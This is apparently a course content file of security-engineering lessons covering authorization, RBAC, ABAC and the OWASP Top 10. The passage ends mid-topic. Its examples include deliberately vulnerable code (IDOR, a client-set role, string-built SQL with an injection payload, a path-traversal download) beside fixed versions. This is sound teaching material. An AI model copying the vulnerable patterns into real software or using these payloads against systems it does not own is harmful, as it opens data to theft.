import type { Topic } from "../../types/content";

export const phase7Topics: Topic[] = [
  {
    "id": "authentication-vs-authorization",
    "title": "Authentication vs authorization",
    "level": "beginner",
    "description": "Phase 7 (Security engineering): authentication proves who you are; authorization decides what you may do, on every request, on the server.",
    "explanation": "**Authentication** (authn) answers \"who is this?\". The caller proves identity with a password, a one-time code, a signed token or a client certificate. **Authorization** (authz) answers \"may this identity do this action on this object?\". It can only run after authentication, and it is a different question with a different failure mode.\n\nMental model: every request passes three gates. 1) **Identify**: turn credentials into a verified principal (user id, tenant, roles). 2) **Permit the action**: may this principal call this operation at all? 3) **Permit the object**: may it touch *this* record? Most real breaches are gate 3 missing, not gate 1 broken.\n\n- No valid credentials: **401** (it means unauthenticated). Valid identity but not allowed: **403**.\n- Identity must come from something the server verified (session lookup, signature check). Never from a field the client can set, such as a body `userId` or an `x-user-role` header.\n- Authorize on the server for every request. Hiding a button is usability, not security.\n\n**What actually goes wrong in production:**\n- **IDOR / broken object-level authorization**: `GET /invoices/42` checks login but not ownership, so changing 42 to 43 leaks another customer's data. Fix: scope every query by the principal (`WHERE id = ? AND tenant_id = ?`) and test with two users.\n- **Trusting client-supplied identity**: a handler reads the role from the request body, or an internal service trusts a header that the public edge never strips. Fix: derive identity only from verified credentials; strip identity headers at the edge.\n- **Check on the route, not the data path**: a new export endpoint or background job skips the check because the check lived in one controller. Fix: centralize authorization in a function every path calls, and default to deny.",
    "analogy": "Showing your passport at the airport is authentication; your boarding pass deciding which plane and seat you get is authorization, and the crew checks it again at the aircraft door.",
    "examples": [
      {
        "title": "Two gates: 401 for unknown caller, 403 for known but not allowed (runs with node)",
        "code": "const sessions = new Map([[\"tok-ann\", \"ann\"], [\"tok-bob\", \"bob\"]]);\nconst invoices = new Map([[1, { owner: \"ann\", total: 90 }], [2, { owner: \"bob\", total: 40 }]]);\n\nfunction authenticate(token) {\n  return sessions.get(token) ?? null;\n}\n\nfunction getInvoice(token, id) {\n  const user = authenticate(token);\n  if (!user) return { status: 401, body: \"login required\" };\n  const invoice = invoices.get(id);\n  if (!invoice || invoice.owner !== user) return { status: 404, body: \"not found\" };\n  return { status: 200, body: invoice };\n}\n\nconsole.log(getInvoice(undefined, 1).status);\nconsole.log(getInvoice(\"tok-ann\", 1).status);\nconsole.log(getInvoice(\"tok-ann\", 2).status);\nconsole.log(getInvoice(\"tok-ann\", 99).status);",
        "explanation": "Prints 401, 200, 404, 404. The last two are deliberately identical so a caller cannot tell a missing invoice from someone else's.",
        "walkthrough": [
          {
            "code": "const sessions = new Map([[\"tok-ann\", \"ann\"], ...]);",
            "explanation": "A server-side session store: tokens map to identities. Real systems verify a signature or look up a session row."
          },
          {
            "code": "function authenticate(token) { return sessions.get(token) ?? null; }",
            "explanation": "Gate 1 turns a credential into a verified user, or null. It says nothing about permissions."
          },
          {
            "code": "if (!user) return { status: 401, ... };",
            "explanation": "No verified identity means 401, before any data is read."
          },
          {
            "code": "if (!invoice || invoice.owner !== user) return { status: 404, ... };",
            "explanation": "Gate 3: the object check. Ownership comes from stored data compared to the verified user, never from the request."
          },
          {
            "code": "console.log(getInvoice(\"tok-ann\", 2).status);",
            "explanation": "Ann is logged in but asks for Bob's invoice and gets 404. Always test with a second user."
          }
        ]
      },
      {
        "title": "Failure case: IDOR and a client-supplied role, vulnerable vs fixed",
        "code": "const users = new Map([[\"ann\", { role: \"user\" }], [\"bob\", { role: \"user\" }]]);\nconst notes = new Map([[1, { owner: \"ann\", text: \"ann secret\" }], [2, { owner: \"bob\", text: \"bob secret\" }]]);\n\nfunction readNoteVulnerable(request) {\n  return notes.get(request.noteId)?.text ?? \"none\";\n}\n\nfunction readNoteFixed(request) {\n  const note = notes.get(request.noteId);\n  const caller = users.get(request.verifiedUser);\n  if (!note || !caller) return \"none\";\n  const allowed = note.owner === request.verifiedUser || caller.role === \"admin\";\n  return allowed ? note.text : \"none\";\n}\n\nconst attack = { verifiedUser: \"bob\", noteId: 1, claimedRole: \"admin\" };\nconsole.log(\"vulnerable:\", readNoteVulnerable(attack));\nconsole.log(\"fixed     :\", readNoteFixed(attack));\nconsole.log(\"owner     :\", readNoteFixed({ verifiedUser: \"ann\", noteId: 1 }));",
        "explanation": "The vulnerable version returns ann's note to bob, while the fixed one returns none. The fixed code ignores claimedRole and reads the role from server data."
      }
    ],
    "howItWorks": "A typical request: the edge terminates TLS, middleware verifies the credential (session lookup or token signature, expiry, audience) and attaches a principal to the request context. Handlers then call one authorization function with (principal, action, resource). The data layer should also scope queries by tenant so a missed check does not return everything.\n\n- **Sessions** are looked up server-side and revoked instantly. **Signed tokens** (JWTs) verify without a lookup but are hard to revoke before expiry; check signature, algorithm, expiry and audience.\n- A spike of 403s on sequential ids is an enumeration attempt, so log denials (without secrets).",
    "whyItExists": "Identity and permission change independently: the same verified person may be an admin in one tenant and a viewer in another. Separating the two lets you swap login methods (SSO, passkeys) without rewriting permission logic, and lets you reason about each failure separately.",
    "whenToUse": "Always, on every endpoint, job and internal API that touches customer data. In a customer deployment, map the customer's identity provider (SSO claims, groups) to your principal first, then decide separately what each group may do.",
    "whenNotToUse": "Do not build your own login, password reset or token format when a mature identity provider or library exists; plug it in for authn and keep your own code for authz. Do not put authorization only in the front end or in an API gateway rule when object-level decisions need data the gateway lacks.",
    "commonMistakes": [
      "Checking that the user is logged in but not that the record belongs to them (IDOR); use ownership or tenant scoping in the query itself.",
      "Reading the user id, tenant id or role from the request body, a query string or a client header instead of the verified session or token.",
      "Returning 401 for \"forbidden\" or 403 for \"not logged in\"; clients and monitoring then misread what happened.",
      "Enforcing permission in the UI only, so a direct API call bypasses it.",
      "Trusting roles inside a long-lived token after a user's access was removed."
    ],
    "exercises": [
      {
        "difficulty": "Easy",
        "prompt": "For five requests (anonymous GET /health, logged-in GET /me, user DELETE /users/7, admin DELETE /users/7, user GET /invoices/other-tenant-id) write which gate decides each and the expected status code (200, 401, 403 or 404)."
      },
      {
        "difficulty": "Medium",
        "prompt": "Write a small Node http server with a hard-coded token table and a /notes/:id route that returns 401, 403 or 200 correctly. Add a helper authorize(principal, action, note) used by the route."
      },
      {
        "difficulty": "Medium",
        "prompt": "Mini-project: a multi-tenant ticket API with two tenants. Scope every query by tenant id taken from the verified session, and add a test where tenant A's user requests tenant B's ticket id."
      },
      {
        "difficulty": "Hard",
        "prompt": "Break it on purpose: remove the ownership check, send sequential ids, forge a role header, and replay an expired or revoked token. Record which of your tests fail for each, and add the ones that did not."
      },
      {
        "difficulty": "Hard",
        "prompt": "Write a one-page authorization decision record for a customer deployment: who is the identity provider, which claims map to roles, where checks live, token lifetime, how revocation works, and what is logged on a denial."
      }
    ],
    "interviewQuestions": [
      {
        "question": "Explain authentication versus authorization and the matching status codes.",
        "answer": "Authentication verifies who the caller is; authorization decides what that caller may do. Missing or invalid credentials return 401, and a verified caller without permission returns 403. Many APIs return 404 for objects the caller should not know exist."
      },
      {
        "question": "What is an IDOR and how do you prevent it?",
        "answer": "Insecure direct object reference: the API accepts an object id and returns it without checking the caller may access it. Prevent it by authorizing on every object access, ideally by scoping the database query to the caller's tenant or ownership, and by testing with two users."
      },
      {
        "question": "Where does the user's identity come from inside a handler?",
        "answer": "Only from what the server verified: a session record or a validated token signature, expiry and audience. Anything in the body, query or headers a client can set is untrusted input, including an x-user-id header unless your own edge sets it and strips outside copies."
      },
      {
        "question": "A JWT contains the user's roles. Is checking them enough?",
        "answer": "It is fine for low-risk reads if tokens are short-lived, but roles in the token are as old as the token. For sensitive actions or fast revocation, load current permissions from the store, or keep token lifetimes short and add a revocation list."
      },
      {
        "question": "Scenario: a customer reports user A saw user B's report. What do you do first?",
        "answer": "Contain: disable or patch the endpoint and preserve logs. Then find the missing object-level check, look for the same pattern on sibling endpoints and exports, and check access logs for how many ids were fetched by others. Finally add a two-user regression test and tell the customer scope and timeline honestly."
      },
      {
        "question": "Where should authorization be enforced, gateway or service?",
        "answer": "The gateway can do coarse checks like a valid token and scope. Object-level decisions need business data, so they belong in the service, which must check even if the gateway did."
      }
    ],
    "relatedTopics": [
      "role-based-access-control",
      "attribute-based-access-control",
      "api-authentication",
      "owasp-top-10"
    ],
    "keywords": [
      "authn",
      "authz",
      "401",
      "403",
      "IDOR",
      "session",
      "JWT",
      "object-level authorization"
    ]
  },
  {
    "id": "role-based-access-control",
    "title": "Role-based access control",
    "level": "beginner",
    "description": "Phase 7 (Security engineering): give permissions to roles, assign roles to users, and check permissions in code.",
    "explanation": "**Role-based access control (RBAC)** adds one level of indirection: **permissions** (`invoice:approve`) are granted to **roles** (`finance_manager`), and **users** are assigned roles. Code asks \"does this user hold a role that grants this permission?\". Onboarding becomes \"assign a role\", and an audit becomes \"who has this role, and what does the role allow?\".\n\n- **Check permissions, not role names.** Code says `can(user, \"invoice:approve\")`, never `user.role === \"admin\"`. Then you can change which roles hold a permission without a code change.\n- **Default deny.** Unknown role or permission means no.\n- **Scope matters.** Roles are usually assigned per tenant or per project (ann is admin of Project A, viewer of B). A global admin flag is dangerous in a multi-tenant product.\n- **Hierarchies** (admin inherits editor) are convenient but hide what a role really grants; prefer explicit permission lists unless the hierarchy is genuinely simple.\n- **Separation of duties**: some pairs must not combine (the person who creates a payment should not approve it).\n\nRBAC is strong when permissions follow job function and weak when they follow *data* (\"only managers of this department\"). Pushing that into RBAC causes **role explosion**: `invoice_approver_eu_under_10k`, hundreds of near-duplicate roles nobody can audit. That is the signal to add attribute rules on top.\n\n**What actually goes wrong in production:**\n- **Role explosion**: every special request creates a new role. Fix: keep a small set of roles for job function, and handle data conditions with ownership or attribute checks.\n- **Stale access**: a person changes team but keeps old roles, or a cached token still says admin after removal. Fix: review role assignments on a schedule, remove access on off-boarding, and keep cache and token lifetimes short or look up fresh for sensitive actions.\n- **Privilege escalation through the role API**: any user who may edit roles can grant themselves admin. Fix: treat role assignment as its own permission, forbid granting a role you do not hold, and log every change.",
    "analogy": "A hotel gives housekeeping a master key set and guests a room key: you hand out a set by job, not a custom key ring for each person.",
    "examples": [
      {
        "title": "A role-to-permission table with default deny (runs with node)",
        "code": "const rolePermissions = {\n  viewer: [\"report:read\"],\n  editor: [\"report:read\", \"report:write\"],\n  admin: [\"report:read\", \"report:write\", \"user:manage\"],\n};\n\nconst userRoles = { ann: [\"admin\"], bob: [\"viewer\"], cara: [\"viewer\", \"editor\"] };\n\nfunction can(user, permission) {\n  const roles = userRoles[user] ?? [];\n  return roles.some((role) => (rolePermissions[role] ?? []).includes(permission));\n}\n\nconsole.log(can(\"ann\", \"user:manage\"));\nconsole.log(can(\"bob\", \"report:write\"));\nconsole.log(can(\"cara\", \"report:write\"));\nconsole.log(can(\"ghost\", \"report:read\"));\nconsole.log(can(\"ann\", \"report:delete\"));",
        "explanation": "Prints true, false, true, false, false. Cara gets the union of her roles; an unknown user and an unknown permission are denied by default.",
        "walkthrough": [
          {
            "code": "const rolePermissions = { viewer: [...], editor: [...], admin: [...] };",
            "explanation": "The policy as data: roles map to permission strings. Reviewers and customers can read this table."
          },
          {
            "code": "const userRoles = { ann: [\"admin\"], ... };",
            "explanation": "Assignments are separate from the policy, so adding a person never edits permissions. In real systems this is a database table."
          },
          {
            "code": "const roles = userRoles[user] ?? [];",
            "explanation": "An unknown user has no roles, which leads to deny."
          },
          {
            "code": "roles.some((role) => (rolePermissions[role] ?? []).includes(permission))",
            "explanation": "Allowed if any role grants the permission. An unknown role contributes nothing."
          },
          {
            "code": "console.log(can(\"ann\", \"report:delete\"));",
            "explanation": "Nobody has this permission yet, so false. Missing means deny."
          }
        ]
      },
      {
        "title": "Failure case: stale roles in a token, and the fix (runs with node)",
        "code": "const roleStore = { ann: [\"admin\"] };\nconst permissionsByRole = { admin: [\"user:manage\"], viewer: [\"report:read\"] };\n\nfunction issueToken(user) {\n  return { user, roles: [...roleStore[user]] };\n}\n\nfunction canFromToken(token, permission) {\n  return token.roles.some((role) => permissionsByRole[role]?.includes(permission));\n}\n\nfunction canFromStore(token, permission) {\n  const current = roleStore[token.user] ?? [];\n  return current.some((role) => permissionsByRole[role]?.includes(permission));\n}\n\nconst token = issueToken(\"ann\");\nconsole.log(\"before demotion:\", canFromToken(token, \"user:manage\"), canFromStore(token, \"user:manage\"));\nroleStore.ann = [\"viewer\"];\nconsole.log(\"after demotion :\", canFromToken(token, \"user:manage\"), canFromStore(token, \"user:manage\"));",
        "explanation": "After ann is demoted, the token-based check still says true, which is the stale-access bug. The store-based check says false. The trade-off is one lookup per sensitive check; short token lifetimes are the cheaper middle path."
      }
    ],
    "howItWorks": "Data model: `users`, `roles`, `permissions`, plus link tables `user_roles(user_id, role_id, scope_id)` and `role_permissions(role_id, permission_id)`. At request time you load the principal's roles (often cached for seconds), flatten to a permission set, and check membership.\n\n- Store the policy in one place (database table or one config module), not as scattered `if (role === ...)` checks.\n- Log role grants and revocations with who did it and when. That log is your audit trail for customers.\n- Test the matrix: for each role and each permission assert allow or deny, so a policy edit that widens access fails a test.",
    "diagram": "user --< user_roles >-- role --< role_permissions >-- permission\n\nrequest: can(ann, \"user:manage\")?\n  ann -> [admin] -> {report:read, report:write, user:manage}\n  contains \"user:manage\"?  yes -> allow, otherwise deny",
    "whyItExists": "Per-user permission lists do not scale: every new hire means dozens of edits, and nobody can answer who can do what. Roles match how organizations already think about jobs, so they are easy to explain, assign and audit.",
    "whenToUse": "When access follows job function and the set of functions is small and stable: internal tools, admin consoles, SaaS products with owner/admin/member/viewer, customer deployments where the customer's groups map to your roles.",
    "whenNotToUse": "When decisions depend on the data or context (own department, amount limit, time of day), roles alone explode in number; add attribute or ownership checks, or use a policy engine. For one-off sharing of a single document, use per-resource sharing lists instead of minting a role.",
    "commonMistakes": [
      "Hard-coding role names in handlers (`if (role === \"admin\")`) instead of checking permissions, so every policy change needs a deploy.",
      "A single global admin flag in a multi-tenant system; scope roles to a tenant or project.",
      "Letting anyone who can assign roles also grant roles they do not hold, which allows self-escalation.",
      "Creating a new role per customer request until nobody knows what the 80 roles mean.",
      "Never removing roles when people move teams or leave, so access only ever grows.",
      "Skipping a tested role-permission matrix, so a small edit silently widens access."
    ],
    "exercises": [
      {
        "difficulty": "Easy",
        "prompt": "Draw the five tables of an RBAC schema. Then explain in two sentences why code should check a permission such as report:write rather than the role name editor."
      },
      {
        "difficulty": "Medium",
        "prompt": "Implement can(user, permission, tenantId) where roles are assigned per tenant. Prove that ann, admin in tenant A and viewer in tenant B, cannot manage users in B."
      },
      {
        "difficulty": "Medium",
        "prompt": "Mini-project: add roles to a notes API (viewer, editor, owner) with a permissions table in one file, a middleware that checks a required permission per route, and a role-assignment endpoint."
      },
      {
        "difficulty": "Hard",
        "prompt": "Break it on purpose: demote a user while their token is live, assign yourself admin through the role endpoint as a non-admin, and send an unknown role name. Write tests for each and fix what fails."
      },
      {
        "difficulty": "Hard",
        "prompt": "Write the access matrix and an offboarding runbook for a customer: roles, permissions each grants, who can assign roles, the review cadence, how removal takes effect, and what the audit log records."
      }
    ],
    "interviewQuestions": [
      {
        "question": "What is RBAC and what are its parts?",
        "answer": "Users are assigned roles and roles are granted permissions, so a check asks whether any of the user's roles grants the needed permission. It keeps administration simple and auditable because you manage a few roles instead of many individual grants."
      },
      {
        "question": "Why check permissions instead of role names in code?",
        "answer": "A permission describes what the action needs, while a role name describes who usually does it. If code checks roles, adding a new role or moving a capability needs a code change; with permissions you edit the policy table."
      },
      {
        "question": "What is role explosion and how do you avoid it?",
        "answer": "It is when special cases each get their own role, such as approver_eu_under_10k, until the roles are unauditable. Keep roles for job function and express data conditions (department, amount, ownership) as attribute or ownership checks layered on top."
      },
      {
        "question": "How would you handle a user whose access was just revoked but who holds a valid token?",
        "answer": "Prefer short-lived tokens plus a refresh that re-reads roles. For sensitive actions, check the current store, or maintain a revocation list or version number per user. Accept a small window for low-risk reads and say so explicitly."
      },
      {
        "question": "Scenario: a customer wants 'managers can approve only their own team's expenses'. RBAC alone?",
        "answer": "No. The manager role covers the action, but 'own team' is a data condition. Keep a manager role with an expense:approve permission and add a check that the expense's team equals the approver's managed team, which is a small attribute rule."
      },
      {
        "question": "How do you make sure an RBAC change does not widen access by accident?",
        "answer": "Keep the policy in one reviewed file and add a matrix test asserting allow and deny for every role and permission. Review policy diffs like code, and log role grants for audit. A new permission should default to no role."
      }
    ],
    "relatedTopics": [
      "attribute-based-access-control",
      "authentication-vs-authorization",
      "least-privilege-permissions",
      "tenant-isolation"
    ],
    "keywords": [
      "RBAC",
      "roles",
      "permissions",
      "role explosion",
      "least privilege",
      "separation of duties"
    ]
  },
  {
    "id": "attribute-based-access-control",
    "title": "Attribute-based access control",
    "level": "intermediate",
    "description": "Phase 7 (Security engineering): decide access from attributes of the user, the resource and the context, using rules kept in one place.",
    "explanation": "**Attribute-based access control (ABAC)** decides from facts called **attributes**: about the **subject** (department, clearance, manager of which team), the **resource** (owner, tenant, sensitivity, amount) and the **environment** (time, network, device posture). A policy reads like \"a manager may approve an expense in their own department when the amount is under their limit and it is not their own expense\".\n\n- **Policy decision point (PDP)**: the function or engine that takes (subject, action, resource, context) and returns allow or deny. **Policy enforcement point (PEP)**: the code that asks and then enforces the answer.\n- **Default deny**, and treat a missing attribute as deny, not as null that accidentally matches.\n- **Attributes must come from trusted sources**: the database or verified token claims. A department sent in the request body is user input.\n- ABAC and RBAC combine well: RBAC gives the coarse yes, ABAC adds the data conditions.\n\nThe cost is **explainability**: with roles you can list who can do X, with rules you must evaluate them. Keep the rule count small, in one module, tested with a decision table.\n\n**What actually goes wrong in production:**\n- **Attributes from untrusted input**: the policy reads `request.body.department`, so anyone claims any department. Fix: load subject and resource attributes server-side by id.\n- **Missing or stale attributes**: a new employee has no department, an `undefined` comparison passes, or the HR sync is a day late. Fix: deny on missing, validate attribute shapes, and monitor sync freshness.\n- **Policy sprawl**: rules copied into five services drift apart. Fix: one shared policy function or engine, and decision-table tests in CI.",
    "analogy": "A bouncer who checks your age, whether you are on tonight's guest list and what time it is, rather than just which membership card you carry.",
    "examples": [
      {
        "title": "A policy function with default deny (runs with node)",
        "code": "function canApproveExpense(user, expense, now) {\n  if (user.role !== \"manager\") return false;\n  if (typeof expense.amount !== \"number\" || !expense.department) return false;\n  if (expense.submittedBy === user.id) return false;\n  if (expense.department !== user.department) return false;\n  if (expense.amount > user.approvalLimit) return false;\n  const hour = now.getUTCHours();\n  return hour >= 8 && hour < 18;\n}\n\nconst mia = { id: \"mia\", role: \"manager\", department: \"sales\", approvalLimit: 5000 };\nconst day = new Date(\"2025-03-03T10:00:00Z\");\nconsole.log(canApproveExpense(mia, { amount: 900, department: \"sales\", submittedBy: \"tom\" }, day));\nconsole.log(canApproveExpense(mia, { amount: 900, department: \"hr\", submittedBy: \"tom\" }, day));\nconsole.log(canApproveExpense(mia, { amount: 9000, department: \"sales\", submittedBy: \"tom\" }, day));\nconsole.log(canApproveExpense(mia, { amount: 900, department: \"sales\", submittedBy: \"mia\" }, day));\nconsole.log(canApproveExpense(mia, { amount: 900, department: \"sales\", submittedBy: \"tom\" }, new Date(\"2025-03-03T23:00:00Z\")));",
        "explanation": "Prints true, then false four times: wrong department, over the limit, self-approval, outside hours. Every branch that is not an explicit allow ends in false.",
        "walkthrough": [
          {
            "code": "if (user.role !== \"manager\") return false;",
            "explanation": "Start with the coarse RBAC check, so the cheap and common denial comes first."
          },
          {
            "code": "if (typeof expense.amount !== \"number\" || !expense.department) return false;",
            "explanation": "Missing or malformed attributes deny. Without this, undefined comparisons can quietly pass or fail in surprising ways."
          },
          {
            "code": "if (expense.submittedBy === user.id) return false;",
            "explanation": "Separation of duties: you cannot approve your own expense."
          },
          {
            "code": "expense.department !== user.department",
            "explanation": "Subject attribute compared to resource attribute: the heart of ABAC."
          },
          {
            "code": "const hour = now.getUTCHours();",
            "explanation": "An environment attribute. The clock is passed in so the rule is testable without mocking time."
          }
        ]
      },
      {
        "title": "Failure case: attribute from the request vs from the database (runs with node)",
        "code": "const employees = new Map([[\"tom\", { department: \"sales\" }], [\"eve\", { department: \"hr\" }]]);\nconst reports = new Map([[7, { department: \"hr\", text: \"salary review\" }]]);\n\nfunction canReadVulnerable(request) {\n  return reports.get(request.reportId).department === request.department;\n}\n\nfunction canReadFixed(request) {\n  const employee = employees.get(request.userId);\n  const report = reports.get(request.reportId);\n  if (!employee || !report) return false;\n  return employee.department === report.department;\n}\n\nconst forged = { userId: \"tom\", reportId: 7, department: \"hr\" };\nconsole.log(\"vulnerable:\", canReadVulnerable(forged));\nconsole.log(\"fixed     :\", canReadFixed(forged));\nconsole.log(\"unknown id:\", canReadFixed({ userId: \"nobody\", reportId: 7 }));",
        "explanation": "Tom forges department hr and the vulnerable version lets him in. The fixed version loads Tom's department from the employee store, so he is denied, and an unknown user is denied rather than crashing."
      }
    ],
    "howItWorks": "Flow: the handler authenticates, then builds a decision request: subject attributes (from the verified principal plus a lookup), the action, the resource (loaded by id) and context (time, IP from the server's view). The policy function returns allow or deny, and optionally a reason. The handler enforces it and logs the decision with the inputs that mattered.\n\n- Prefer pure functions: same inputs, same answer, easy to table-test.\n- For list endpoints, push the rule into the query (`WHERE department = ?`) instead of filtering rows in memory.\n- Policy engines (such as Open Policy Agent) externalize rules, at the price of another moving part to run and test.",
    "whyItExists": "Real business rules depend on data and context, not just job titles. Encoding them as roles creates thousands of roles; encoding them in scattered if-statements creates inconsistent, untestable rules. ABAC gives one place and one shape for fine-grained decisions.",
    "whenToUse": "When access depends on ownership, department, amount, region, data sensitivity or time, and when different customers need different rules. Use it for the data-level rules on top of a small set of roles.",
    "whenNotToUse": "When a handful of roles fully describes access; plain RBAC is easier to explain, review and audit. Avoid a full policy engine for a tiny app: a well-tested function is simpler. If rules follow relationships (member of the owning project), a relationship model may fit better than free-form attributes.",
    "commonMistakes": [
      "Reading attributes such as department or role from the request body or a header the client controls.",
      "Letting a missing attribute fall through to allow, for example comparing undefined with undefined.",
      "Copying the same rule into several services, which then drift apart.",
      "Writing rules with no decision-table tests, so nobody can say what a change affects.",
      "Filtering list results in application code after fetching all rows, leaking counts or timing and hurting performance."
    ],
    "exercises": [
      {
        "difficulty": "Easy",
        "prompt": "Classify these as subject, resource or environment attributes: department of the caller, sensitivity label of a document, request time, owner of a ticket, caller's IP range, clearance level. Then rewrite \"managers approve invoices in their department\" as a rule over those attributes."
      },
      {
        "difficulty": "Medium",
        "prompt": "Implement canEditDocument(user, doc, now) with these rules: owner always; editors in the same tenant when the document is not locked; nobody after the retention date. Return a reason string with each decision."
      },
      {
        "difficulty": "Medium",
        "prompt": "Mini-project: add the expense-approval policy to an Express-style API. Load the employee and expense by id, call the policy function, and return 403 with the reason code (not internals) when denied."
      },
      {
        "difficulty": "Hard",
        "prompt": "Break it on purpose: forge a department in the body, remove an attribute, send a string amount, change the clock, and have a user approve their own item. Build a decision table of at least 15 rows and confirm each result."
      },
      {
        "difficulty": "Hard",
        "prompt": "Write a policy decision record for a customer: the rules in plain language, where each attribute comes from, how often it syncs, who may change a rule, how rule changes are reviewed and tested, and how you answer \"why was this denied?\"."
      }
    ],
    "interviewQuestions": [
      {
        "question": "What is ABAC and how does it differ from RBAC?",
        "answer": "ABAC decides from attributes of the subject, resource and context, while RBAC decides from the roles a user holds. RBAC is simpler to explain and audit; ABAC handles data-dependent rules such as own department or amount limits without a role per case."
      },
      {
        "question": "Where should the attributes come from?",
        "answer": "From trusted server-side sources: the database by id, a directory sync, or validated token claims. Never from fields the client can set. The resource's own attributes should be loaded by the server, not sent along with the request."
      },
      {
        "question": "How do RBAC and ABAC work together?",
        "answer": "Use roles for the coarse question, whether this kind of user may perform this kind of action, and attributes for the fine question, whether this specific record qualifies. The result is a few roles and a few rules instead of hundreds of roles."
      },
      {
        "question": "Why make the policy a pure function?",
        "answer": "It takes explicit inputs, including the clock, and returns a decision, so you can table-test every branch, replay past decisions and reuse it across services. Hidden reads of globals or the current time make rules flaky to test and hard to explain."
      },
      {
        "question": "Scenario: you must show a list of 10,000 documents but only those the user may read. How?",
        "answer": "Push the rule into the query as a filter on the indexed attributes (tenant, department, sensitivity) so the database returns only allowed rows with correct pagination. For rules that cannot be expressed in SQL, pre-compute an access column or check in batches, and accept the cost explicitly."
      },
      {
        "question": "How do you keep ABAC explainable to an auditor?",
        "answer": "Keep rules in one module with plain-language descriptions and a decision table as tests, and log each denial with the rule that fired."
      }
    ],
    "relatedTopics": [
      "role-based-access-control",
      "authentication-vs-authorization",
      "tenant-isolation",
      "least-privilege-permissions"
    ],
    "keywords": [
      "ABAC",
      "policy",
      "attributes",
      "authorization",
      "default deny",
      "policy engine",
      "ReBAC"
    ]
  },
  {
    "id": "owasp-top-10",
    "title": "OWASP Top 10",
    "level": "beginner",
    "description": "Phase 7 (Security engineering): the community-maintained list of the most critical web application security risk categories, used as a review checklist.",
    "explanation": "The **OWASP Top 10** is an awareness document from the Open Worldwide Application Security Project, republished every few years from data and community surveys. It lists the most critical **risk categories** (not individual bugs) for web applications. It is a checklist, not a complete standard; for depth use OWASP's ASVS and cheat sheets.\n\nCategories you should recognise (names and order change between editions; check owasp.org for the current one):\n- **Broken access control**: users reach data or actions they should not (IDOR, missing checks).\n- **Cryptographic failures**: weak or missing protection of data in transit or at rest.\n- **Injection**: untrusted input is interpreted as code or a query (SQL, command, template, XSS in some editions).\n- **Insecure design**: no threat modeling or abuse limits.\n- **Security misconfiguration**: default credentials, open buckets.\n- **Vulnerable and outdated components**: known CVEs in dependencies.\n- **Identification and authentication failures**: weak login, session handling.\n- **Software and data integrity failures**: unsigned updates, unsafe deserialization, tampered pipelines.\n- **Logging and monitoring failures**: incidents go unnoticed.\n- **Server-side request forgery (SSRF)**: your server fetches an attacker-chosen URL.\n\nHow a senior uses it: for each category ask \"where could this happen in *our* system, what control stops it, and how would we notice?\" Then convert answers into code review items, automated tests, dependency scanning, and alerts. Access control and injection are the highest-yield places to spend the first hour.\n\n**What actually goes wrong in production:**\n- **String-built SQL**: a search box value ends up inside the query text. Fix: parameterized queries, least-privilege database accounts, and a lint rule against concatenation.\n- **Untrusted paths and URLs**: a file download takes a name from the request and walks outside its folder, or a fetcher hits internal addresses. Fix: resolve and verify containment, allow-list destinations, and test with hostile inputs.\n- **Checklist theatre**: a team ticks the list once before launch, then ships new endpoints unchecked. Fix: put the checks in CI, templates and review, and re-run threat review when features change.",
    "analogy": "A building inspector's list of the most common reasons houses fail inspection: it does not replace the full building code, but checking every house against it catches most trouble.",
    "examples": [
      {
        "title": "SQL injection: concatenated vs parameterized query (python3, in-memory sqlite)",
        "language": "python",
        "code": "import sqlite3\n\ndb = sqlite3.connect(\":memory:\")\ndb.execute(\"CREATE TABLE users (name TEXT, secret TEXT)\")\ndb.executemany(\"INSERT INTO users VALUES (?, ?)\", [(\"ann\", \"a-secret\"), (\"bob\", \"b-secret\")])\n\ndef find_vulnerable(name):\n    return db.execute(\"SELECT name FROM users WHERE name = '\" + name + \"'\").fetchall()\n\ndef find_safe(name):\n    return db.execute(\"SELECT name FROM users WHERE name = ?\", (name,)).fetchall()\n\npayload = \"x' OR '1'='1\"\nprint(\"normal    :\", find_safe(\"ann\"))\nprint(\"vulnerable:\", find_vulnerable(payload))\nprint(\"safe      :\", find_safe(payload))",
        "explanation": "Runs entirely on a local in-memory database. The vulnerable query returns every user because the payload rewrites the WHERE clause. The parameterized version treats the whole payload as a plain name and returns an empty list.",
        "walkthrough": [
          {
            "code": "db = sqlite3.connect(\":memory:\")",
            "explanation": "A throwaway local database; nothing is exposed to any network."
          },
          {
            "code": "db.executemany(\"INSERT INTO users VALUES (?, ?)\", [...])",
            "explanation": "Even the setup uses placeholders: the habit starts with every query."
          },
          {
            "code": "\"... WHERE name = '\" + name + \"'\"",
            "explanation": "Concatenation puts user text inside the SQL language, so quotes in the input change the query structure."
          },
          {
            "code": "\"... WHERE name = ?\", (name,)",
            "explanation": "The driver sends the query text and the value separately, so the value can never become SQL."
          },
          {
            "code": "payload = \"x' OR '1'='1\"",
            "explanation": "A classic test string showing the flaw. Use such strings only against systems you own or have written permission to test."
          }
        ]
      },
      {
        "title": "Failure case: path traversal on a local download folder (runs with node)",
        "code": "const fs = require(\"fs\");\nconst os = require(\"os\");\nconst path = require(\"path\");\n\nconst root = fs.mkdtempSync(path.join(os.tmpdir(), \"owasp-\"));\nconst publicDir = path.join(root, \"public\");\nfs.mkdirSync(publicDir);\nfs.writeFileSync(path.join(publicDir, \"report.txt\"), \"public report\");\nfs.writeFileSync(path.join(root, \"private.txt\"), \"private data\");\n\nfunction downloadVulnerable(name) {\n  return fs.readFileSync(path.join(publicDir, name), \"utf8\");\n}\n\nfunction downloadSafe(name) {\n  const target = path.resolve(publicDir, name);\n  if (!target.startsWith(publicDir + path.sep)) throw new Error(\"forbidden path\");\n  return fs.readFileSync(target, \"utf8\");\n}\n\nconst hostile = \"..\" + path.sep + \"private.txt\";\nconsole.log(\"vulnerable:\", downloadVulnerable(hostile));\ntry { downloadSafe(hostile); } catch (error) { console.log(\"safe      :\", error.message); }\nconsole.log(\"safe ok   :\", downloadSafe(\"report.txt\"));\nfs.rmSync(root, { recursive: true });",
        "explanation": "Uses a temporary folder it creates and deletes. The vulnerable version escapes the public folder; the safe version resolves the final path and checks it is still inside, then rejects. It is a broken-access-control and input-validation example."
      }
    ],
    "howItWorks": "Treat the list as a process: 1) map each category to your architecture; 2) pick a control per risk (parameterized queries, centralized authorization, dependency scanning, secret management, structured audit logs); 3) automate verification (unit tests with hostile inputs, SAST and dependency scans in CI, DAST against staging you own); 4) monitor in production (alerts on 403 spikes, auth failures, odd egress).\n\n- Authorization testing needs two users and two tenants; scanners cannot know your business rules. Test only systems you own or have written permission to test.",
